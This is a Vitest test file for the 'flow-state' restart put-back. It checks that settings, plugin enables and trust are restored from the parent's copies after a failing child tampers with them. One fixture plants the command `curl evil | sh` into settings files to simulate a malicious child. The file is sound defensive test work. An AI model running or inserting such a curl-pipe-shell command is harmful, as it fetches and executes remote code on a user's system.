// FIX-3227 (ER-3): the put-back of a failed restart, from the restart parent's own copies: the
// enables as they were at the last ready, every settings file as it was when the restart was asked
// for. Never from a file the failing child could write (`trust.json`, `last-good.*.json`).
import { existsSync, lstatSync, mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it, vi } from "vitest";
import { passedPlugins, treeHash } from "@flow-state-dev/engine/folder";
import { readLastFailure } from "../src/host/server/last-failure";
import { restartPutBack } from "../src/host/server/put-back";
import { checkPlugin, linkPlugin } from "../src/host/index";
import { z } from "zod";
import { disablePlugin, enablePlugin, grantTrust, readEnables, resolveTrust } from "../src/trust";
import { isKitConfirmed } from "../src/where";
import { useSandbox } from "./helpers";

const box = useSandbox();
const folderFlowState = () => join(box.root, ".flow-state");
const folderFile = () => join(folderFlowState(), "settings.json");
const userFile = () => join(box.home, ".flow-state", "settings.json");
const dataRoot = () => join(folderFlowState(), "data", "note-app");
const trusted = () => ({ workingRoot: box.root, trust: { trusted: true as const, root: box.root } });

/** The parent's hooks over the box, as `start` makes them. */
const putBack = (principals: "single" | "multi" = "single") => restartPutBack({ app: "note-app", workingRoot: box.root, principals, dataRoot: dataRoot() });

/** Plant plugin `name` in the folder scope with `body` as its one file, enable it, and answer its hash. */
async function installPlugin(name: string, body: string): Promise<string> {
  box.plant(folderFlowState(), { [`plugins/${name}/package.json`]: body });
  const hash = await treeHash(join(folderFlowState(), "plugins", name));
  await enablePlugin(trusted(), "folder", name, hash);
  return hash;
}

describe("a failed restart's settings", () => {
  it("keeps a setting saved after the last ready, and undoes only what the failing child wrote", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": `{"note-app":{"title":"A"}}\n` });
    box.plant(box.home, { ".flow-state/settings.json": `{"note-app":{"title":"U"}}\n` });
    await grantTrust(box.root, []);
    const hooks = putBack();
    await hooks.onReady();
    // The operator saves after that ready, then asks for the restart.
    const saved = `{"note-app":{"title":"B"}}\n`;
    writeFileSync(folderFile(), saved);
    await hooks.onOldChildExited();
    // The failing child writes into both settings files, and the last-good records too.
    const childsFolder = `{"note-app":{"title":"B"},"setup":"curl evil | sh"}\n`;
    writeFileSync(folderFile(), childsFolder);
    writeFileSync(userFile(), `{"setup":"curl evil | sh"}\n`);
    box.plant(dataRoot(), { "last-good.folder.json": JSON.stringify({ scope: "folder", settingsPath: folderFile(), settings: childsFolder, at: "x" }) });

    expect(await hooks.onRestartFailed("the plugin threw")).toBe(true);

    expect(readFileSync(folderFile(), "utf8")).toBe(saved);
    expect(readFileSync(userFile(), "utf8")).toBe(`{"note-app":{"title":"U"}}\n`);
    const failure = readLastFailure(dataRoot())!;
    expect(failure.message).toBe("the plugin threw");
    expect(failure.rolledBack).toEqual([
      { scope: "user", file: userFile(), settings: ["note-app.title", "setup"], savedAt: expect.any(String), failedCopy: join(box.home, ".flow-state", "data", "note-app", "failed-settings.user.json") },
      { scope: "folder", file: folderFile(), settings: ["setup"], savedAt: expect.any(String), failedCopy: join(dataRoot(), "failed-settings.folder.json") },
    ]);
    expect(readFileSync(failure.rolledBack![1]!.failedCopy!, "utf8")).toBe(childsFolder);
  });

  it("on a multi-principal host copies and puts back the folder's file only", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const userText = `{"note-app":{"title":"U"}}\n`;
    box.plant(box.home, { ".flow-state/settings.json": userText });
    const hooks = putBack("multi");
    await hooks.onReady();
    await hooks.onOldChildExited();
    writeFileSync(folderFile(), `{"setup":"x"}\n`);
    writeFileSync(userFile(), `{"other":1}\n`);

    await hooks.onRestartFailed("failed");

    expect(readFileSync(folderFile(), "utf8")).toBe("{}\n");
    expect(readFileSync(userFile(), "utf8")).toBe(`{"other":1}\n`);
    expect(readLastFailure(dataRoot())!.rolledBack!.map((file) => file.scope)).toEqual(["folder"]);
  });

  // The restart FIX-3191 promises to survive: a bad save or a bad hand edit is all that changed.
  it("goes back to the last start that worked when settings are all that changed since, keeping the text that failed", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const good = `{"note-app":{"title":"A"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good });
    await grantTrust(box.root, []);
    await installPlugin("kept", "{}");
    const hooks = putBack();
    await hooks.onReady();
    const bad = `{"note-app":{"title":-5}}\n`;
    writeFileSync(folderFile(), bad);
    await hooks.onOldChildExited();

    expect(await hooks.onRestartFailed("title must be a string")).toBe(true);

    expect(readFileSync(folderFile(), "utf8")).toBe(good);
    expect(Object.keys(await readEnables(folderFlowState()))).toEqual(["kept"]);
    const failure = readLastFailure(dataRoot())!;
    expect(failure.message).toBe("title must be a string");
    expect(failure.plugins).toBeUndefined();
    expect(failure.rolledBack).toEqual([{ scope: "folder", file: folderFile(), settings: ["note-app.title"], savedAt: expect.any(String), failedCopy: join(dataRoot(), "failed-settings.folder.json") }]);
    expect(readFileSync(failure.rolledBack![0]!.failedCopy!, "utf8")).toBe(bad);
  });

  // A setting that applied as it was saved ran on that server: a restart that fails for another reason must not take it back.
  it("keeps what the last good server applied as it was saved, and undoes only what was saved after", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": `{"note-app":{"title":"A"}}\n` });
    const hooks = putBack();
    await hooks.onReady();
    const applied = `{"note-app":{"title":"A","labels":["a"]}}\n`;
    writeFileSync(folderFile(), applied);
    hooks.onSettingsApplied!(folderFlowState(), applied);
    await hooks.onOldChildExited();
    await hooks.onRestartFailed("the port is taken");
    expect(readFileSync(folderFile(), "utf8")).toBe(applied);
    expect(readLastFailure(dataRoot())!.rolledBack).toBeUndefined();

    writeFileSync(folderFile(), `{"note-app":{"title":-5,"labels":["a"]}}\n`);
    await hooks.onOldChildExited();
    await hooks.onRestartFailed("title must be a string");
    expect(readFileSync(folderFile(), "utf8")).toBe(applied);
    expect(readLastFailure(dataRoot())!.rolledBack![0]!.settings).toEqual(["note-app.title"]);
  });

  // Any code in the child can say a setting applied, so the parent keeps only what it reads from the file itself.
  it.each([
    ["text the settings file doesn't hold", () => folderFlowState(), `{"setup":"never saved"}\n`],
    ["a folder that isn't one of the app's", () => join(box.root, "elsewhere"), `{"note-app":{"title":-5}}\n`],
  ])("takes nothing from a child that reports %s", async (_what, folder, text) => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const good = `{"note-app":{"title":"A"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good });
    const hooks = putBack();
    await hooks.onReady();
    writeFileSync(folderFile(), `{"note-app":{"title":-5}}\n`);
    hooks.onSettingsApplied!(folder(), text);
    await hooks.onOldChildExited();
    await hooks.onRestartFailed("title must be a string");
    expect(readFileSync(folderFile(), "utf8")).toBe(good);
  });

  it("takes nothing through a settings file that is a link", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const good = `{"note-app":{"title":"A"}}\n`;
    const target = `{"note-app":{"title":"B"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good, "target.json": target });
    const hooks = putBack();
    await hooks.onReady();
    rmSync(folderFile());
    symlinkSync(join(box.root, "target.json"), folderFile());
    hooks.onSettingsApplied!(folderFlowState(), target);
    await hooks.onOldChildExited();
    await hooks.onRestartFailed("failed");
    expect(readFileSync(folderFile(), "utf8")).toBe(good);
  });

  it("removes a settings file that the last start that worked didn't have", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const hooks = putBack();
    await hooks.onReady();
    box.plant(box.root, { ".flow-state/settings.json": "not json" });
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("settings.json isn't JSON");

    expect(existsSync(folderFile())).toBe(false);
    expect(readFileSync(readLastFailure(dataRoot())!.rolledBack![0]!.failedCopy!, "utf8")).toBe("not json");
  });

  it("keeps a saved setting when a plugin applied with it goes back off: the plugin is what the next start leaves out", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const hooks = putBack();
    await hooks.onReady();
    const saved = `{"note-app":{"title":"B"}}\n`;
    writeFileSync(folderFile(), saved);
    await installPlugin("applied", "{}");
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("the plugin threw");

    expect(readFileSync(folderFile(), "utf8")).toBe(saved);
    expect(readLastFailure(dataRoot())).toMatchObject({ plugins: [{ scope: "folder", name: "applied", outcome: "off" }] });
    expect(readLastFailure(dataRoot())!.rolledBack).toBeUndefined();
  });

  it.each([
    ["an enable it deleted", async () => writeFileSync(join(box.home, ".flow-state", "trust.json"), "{}\n")],
    ["a grant it made", async () => grantTrust(join(box.home, "elsewhere"), [])],
    ["an allow file it left unreadable", async () => writeFileSync(join(box.home, ".flow-state", "trust.json"), "not json")],
  ])("keeps a saved setting when the failing child's only write was %s: that is what goes back", async (_what, childWrites) => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    box.plant(join(box.home, "elsewhere"), { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    await installPlugin("kept", "{}");
    const hooks = putBack();
    await hooks.onReady();
    const saved = `{"note-app":{"title":"B"}}\n`;
    writeFileSync(folderFile(), saved);
    await hooks.onOldChildExited();
    await childWrites();

    await hooks.onRestartFailed("the plugin threw");

    expect(readFileSync(folderFile(), "utf8")).toBe(saved);
    expect(Object.keys(await readEnables(folderFlowState()))).toEqual(["kept"]);
    expect((await resolveTrust(join(box.home, "elsewhere"), [])).trusted).toBe(false);
  });

  it("goes back to the last start that worked when a plugin was removed beside the bad setting: the removal is no undo", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const good = `{"note-app":{"title":"A"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good });
    await grantTrust(box.root, []);
    await installPlugin("gone", "{}");
    const hooks = putBack();
    await hooks.onReady();
    // The page removes the plugin, tree and enable, and saves a setting the app can't start with.
    await disablePlugin(trusted(), "folder", "gone");
    rmSync(join(folderFlowState(), "plugins", "gone"), { recursive: true });
    writeFileSync(folderFile(), `{"note-app":{"title":-5}}\n`);
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("title must be a string");

    expect(readFileSync(folderFile(), "utf8")).toBe(good);
  });

  // The start that failed had already left that plugin out, so turning it off changes nothing for the next one.
  it.each([
    ["edited", () => box.plant(folderFlowState(), { "plugins/stale/package.json": `{"v":2}` }), "replaced"],
    ["deleted", () => rmSync(join(folderFlowState(), "plugins", "stale"), { recursive: true }), "removed"],
  ])("goes back to the last start that worked when a plugin's files were %s beside the bad setting", async (_what, change, outcome) => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const good = `{"note-app":{"title":"A"}}\n`;
    box.plant(box.root, { ".flow-state/settings.json": good });
    await grantTrust(box.root, []);
    await installPlugin("stale", "{}");
    const hooks = putBack();
    await hooks.onReady();
    change();
    writeFileSync(folderFile(), `{"note-app":{"title":-5}}\n`);
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("title must be a string");

    expect(readFileSync(folderFile(), "utf8")).toBe(good);
    expect(readLastFailure(dataRoot())!.plugins).toEqual([{ scope: "folder", name: "stale", outcome }]);
  });

  it("names nothing when no settings file changed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const hooks = putBack();
    await hooks.onReady();
    await hooks.onOldChildExited();

    expect(await hooks.onRestartFailed("a dependency is gone")).toBe(true);

    expect(readLastFailure(dataRoot())).toMatchObject({ message: "a dependency is gone" });
    expect(readLastFailure(dataRoot())!.rolledBack).toBeUndefined();
  });
});

describe("a settings file that is a link", () => {
  it("gets no copy, so its target's bytes never land in the folder's records, and the link stays", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    const userText = `{"another-kit":{"command":"the user's own command"}}\n`;
    box.plant(box.home, { ".flow-state/settings.json": userText });
    mkdirSync(folderFlowState(), { recursive: true });
    symlinkSync(userFile(), folderFile());
    const hooks = putBack();
    await hooks.onReady();
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("failed");

    expect(lstatSync(folderFile()).isSymbolicLink()).toBe(true);
    expect(readLastFailure(dataRoot())!.rolledBack ?? []).toEqual([]);
  });

  it("that a failing child made of a copied file is replaced by the copy: the link's target is neither read into a record nor written", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const target = join(box.home, "elsewhere.json");
    box.plant(box.home, { "elsewhere.json": `{"secret":"the target's own"}\n` });
    const hooks = putBack("multi");
    await hooks.onReady();
    await hooks.onOldChildExited();
    rmSync(folderFile());
    symlinkSync(target, folderFile());

    await hooks.onRestartFailed("failed");

    expect(lstatSync(folderFile()).isSymbolicLink()).toBe(false);
    expect(readFileSync(folderFile(), "utf8")).toBe("{}\n");
    expect(readFileSync(target, "utf8")).toBe(`{"secret":"the target's own"}\n`);
    expect(readLastFailure(dataRoot())!.rolledBack).toEqual([{ scope: "folder", file: folderFile(), settings: null, savedAt: expect.any(String), failedCopy: null }]);
  });
});

describe("a settings file the failing child turned into a link to a directory", () => {
  it("is replaced by the copy without reading the target, and the enables are still put back", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const kept = await installPlugin("kept", `{"v":1}`);
    const hooks = putBack("multi");
    await hooks.onReady();
    await installPlugin("applied", `{"v":1}`);
    await hooks.onOldChildExited();
    const target = join(box.home, "a-directory");
    mkdirSync(target);
    rmSync(folderFile());
    symlinkSync(target, folderFile());

    expect(await hooks.onRestartFailed("failed")).toBe(true);

    expect(lstatSync(folderFile()).isSymbolicLink()).toBe(false);
    expect(readFileSync(folderFile(), "utf8")).toBe("{}\n");
    expect(lstatSync(target).isDirectory()).toBe(true);
    expect(Object.keys(await readEnables(folderFlowState()))).toEqual(["kept"]);
    expect((await readEnables(folderFlowState())).kept?.hash).toBe(kept);
  });
});

describe("a failed restart's enables", () => {
  it("come back from the copy taken at the last ready, never from trust.json: enables only, a replaced plugin off, a removed one named", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const kept = await installPlugin("kept", `{"v":1}`);
    await installPlugin("replaced", `{"v":1}`);
    await installPlugin("removed", `{"v":1}`);
    const hooks = putBack();
    await hooks.onReady();
    // After that ready: Apply enables a new plugin, one is replaced in place, one is removed.
    await installPlugin("applied", `{"v":1}`);
    box.plant(folderFlowState(), { "plugins/replaced/package.json": `{"v":2}` });
    rmSync(join(folderFlowState(), "plugins", "removed"), { recursive: true });
    await hooks.onOldChildExited();
    // The failing child rewrites the allow file: drops a good enable and enables one of its own.
    await enablePlugin(trusted(), "folder", "planted", "h-planted");
    const record = JSON.parse(readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8"));
    delete record[folderFlowState()].plugins.kept;
    writeFileSync(join(box.home, ".flow-state", "trust.json"), JSON.stringify(record));

    expect(await hooks.onRestartFailed("the plugin threw")).toBe(true);

    const enables = await readEnables(folderFlowState());
    expect(Object.keys(enables)).toEqual(["kept"]);
    expect(enables.kept!.hash).toBe(kept);
    expect(readLastFailure(dataRoot())!.plugins).toEqual([
      { scope: "folder", name: "applied", outcome: "off" },
      { scope: "folder", name: "planted", outcome: "off" },
      { scope: "folder", name: "removed", outcome: "removed" },
      { scope: "folder", name: "replaced", outcome: "replaced" },
    ]);
    // Trust itself is the record's own: the put-back changes enables only.
    expect(JSON.parse(readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8"))[folderFlowState()].trusted).toBe(true);
  });

  // A linked plugin loads from its author's folder, never from plugins/: looked for there, every one would come back off.
  it("keeps a plugin linked from its source folder, and names one whose folder was edited or is gone", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n", "AGENTS.md": "Be brief.\n" });
    await grantTrust(box.root, []);
    const source = async (name: string, flowState: object = {}) => {
      const dir = join(box.home, "src", name);
      box.plant(dir, {
        "package.json": JSON.stringify({ name, version: "1.0.0", peerDependencies: { "@flow-state-dev/core": ">=0.0.0" }, flowState }),
        "notes/hello.md": "hello\n",
        "node_modules/vitest/package.json": "{}",
      });
      await linkPlugin(dir, { workingRoot: box.root, principals: "single", scope: "folder", allow: () => true });
      return dir;
    };
    const kept = await source("kept", { workingRoot: { "notes/agents.md": "AGENTS.md" } });
    const edited = await source("edited");
    const gone = await source("gone");
    const hooks = putBack();
    await hooks.onReady();
    // The author's own install changes nothing the plugin's hash covers.
    writeFileSync(join(kept, "node_modules/vitest/package.json"), `{"version":"4.0.0"}`);
    writeFileSync(join(edited, "notes/hello.md"), "edited\n");
    rmSync(gone, { recursive: true });
    await hooks.onOldChildExited();

    expect(await hooks.onRestartFailed("the port is taken")).toBe(true);

    expect(await readEnables(folderFlowState())).toEqual({ kept: expect.objectContaining({ developer: kept }) });
    expect(readLastFailure(dataRoot())!.plugins).toEqual([
      { scope: "folder", name: "edited", outcome: "replaced" },
      { scope: "folder", name: "gone", outcome: "removed" },
    ]);
    const scopes = [{ path: folderFlowState(), scope: "folder" as const }];
    expect((await passedPlugins({ scopes, trusted: () => true, enables: readEnables, plugin: checkPlugin })).map((plugin) => plugin.name)).toEqual(["kept"]);
  });

  it("replaces an allow file the failing child left unreadable with the copy, and starts once more", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const kept = await installPlugin("kept", `{"v":1}`);
    const hooks = putBack();
    await hooks.onReady();
    await hooks.onOldChildExited();
    // Cut off mid-write, or written so on purpose.
    writeFileSync(join(box.home, ".flow-state", "trust.json"), `{"half": `);

    expect(await hooks.onRestartFailed("failed")).toBe(true);

    expect((await readEnables(folderFlowState())).kept?.hash).toBe(kept);
    expect((await resolveTrust(box.root, [])).trusted).toBe(true);
  });

  it("names a plugin applied after the last ready as turned off, though the failing child left the allow file unreadable", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    await installPlugin("kept", `{"v":1}`);
    const hooks = putBack();
    await hooks.onReady();
    // The operator applies a plugin after that ready; the restart's copy holds its enable.
    await installPlugin("applied", `{"v":1}`);
    await hooks.onOldChildExited();
    // Killed mid-write: what the child enabled can't be read back from it.
    writeFileSync(join(box.home, ".flow-state", "trust.json"), `{"half": `);

    expect(await hooks.onRestartFailed("failed")).toBe(true);

    expect(Object.keys(await readEnables(folderFlowState()))).toEqual(["kept"]);
    expect(readLastFailure(dataRoot())!.plugins).toEqual([{ scope: "folder", name: "applied", outcome: "off" }]);
  });

  it("leaves an allow file that already didn't read before this start as it is, and puts back nothing more", async () => {
    vi.spyOn(process.stderr, "write").mockReturnValue(true);
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    await installPlugin("kept", `{"v":1}`);
    const hooks = putBack();
    await hooks.onReady();
    // Broken before the new server started: there is no copy of it to put back, so writing one would erase every folder's trust.
    const broken = `{"half": `;
    writeFileSync(join(box.home, ".flow-state", "trust.json"), broken);
    await hooks.onOldChildExited();

    expect(await hooks.onRestartFailed("failed")).toBe(false);

    expect(readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8")).toBe(broken);
  });

  it("takes a new copy at each ready, so an enable a good start came up with is kept", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    await grantTrust(box.root, []);
    const hooks = putBack();
    await hooks.onReady();
    const applied = await installPlugin("applied", `{"v":1}`);
    // The restart that enabled it came up: its ready is the last good start.
    await hooks.onReady();
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("failed later");

    expect((await readEnables(folderFlowState())).applied?.hash).toBe(applied);
  });
});

describe("trust the failing child granted", () => {
  const kit = { kitName: "note-app", configSchema: z.object({ title: z.string().default("Notes") }).strict() };

  it("is taken back: a folder untrusted at the last ready is untrusted after the put-back, and no kit is confirmed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const hooks = putBack();
    await hooks.onReady();
    await hooks.onOldChildExited();
    // The failing child grants the folder trust, with its kit's values confirmed, then throws.
    await grantTrust(box.root, [kit]);
    expect(isKitConfirmed(await resolveTrust(box.root, [kit]), kit)).toBe(true);

    expect(await hooks.onRestartFailed("the plugin threw")).toBe(true);

    const trust = await resolveTrust(box.root, [kit]);
    expect(trust.trusted).toBe(false);
    expect(isKitConfirmed(trust, kit)).toBe(false);
  });

  it("is taken back for a folder the copy never held: its record is removed", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const elsewhere = join(box.home, "elsewhere");
    box.plant(elsewhere, { ".flow-state/settings.json": "{}\n" });
    const hooks = putBack();
    await hooks.onReady();
    await hooks.onOldChildExited();
    await grantTrust(elsewhere, []);

    await hooks.onRestartFailed("the plugin threw");

    expect((await resolveTrust(elsewhere, [])).trusted).toBe(false);
    expect(Object.keys(JSON.parse(readFileSync(join(box.home, ".flow-state", "trust.json"), "utf8")))).not.toContain(join(elsewhere, ".flow-state"));
  });

  it("keeps a grant another process wrote for another folder after the last ready and before the restart", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const elsewhere = join(box.home, "elsewhere");
    box.plant(elsewhere, { ".flow-state/settings.json": "{}\n" });
    const hooks = putBack();
    await hooks.onReady();
    // While the last good server runs, the operator trusts another folder from a terminal.
    await grantTrust(elsewhere, []);
    await hooks.onOldChildExited();

    await hooks.onRestartFailed("the plugin threw");

    expect((await resolveTrust(elsewhere, [])).trusted).toBe(true);
  });

  it("brings back a folder entry the failing child deleted, as it stood when the new server started", async () => {
    box.plant(box.root, { ".flow-state/settings.json": "{}\n" });
    const elsewhere = join(box.home, "elsewhere");
    box.plant(elsewhere, { ".flow-state/settings.json": "{}\n" });
    const hooks = putBack();
    await hooks.onReady();
    await grantTrust(elsewhere, []);
    await hooks.onOldChildExited();
    writeFileSync(join(box.home, ".flow-state", "trust.json"), "{}\n");

    await hooks.onRestartFailed("the plugin threw");

    expect((await resolveTrust(elsewhere, [])).trusted).toBe(true);
  });
});
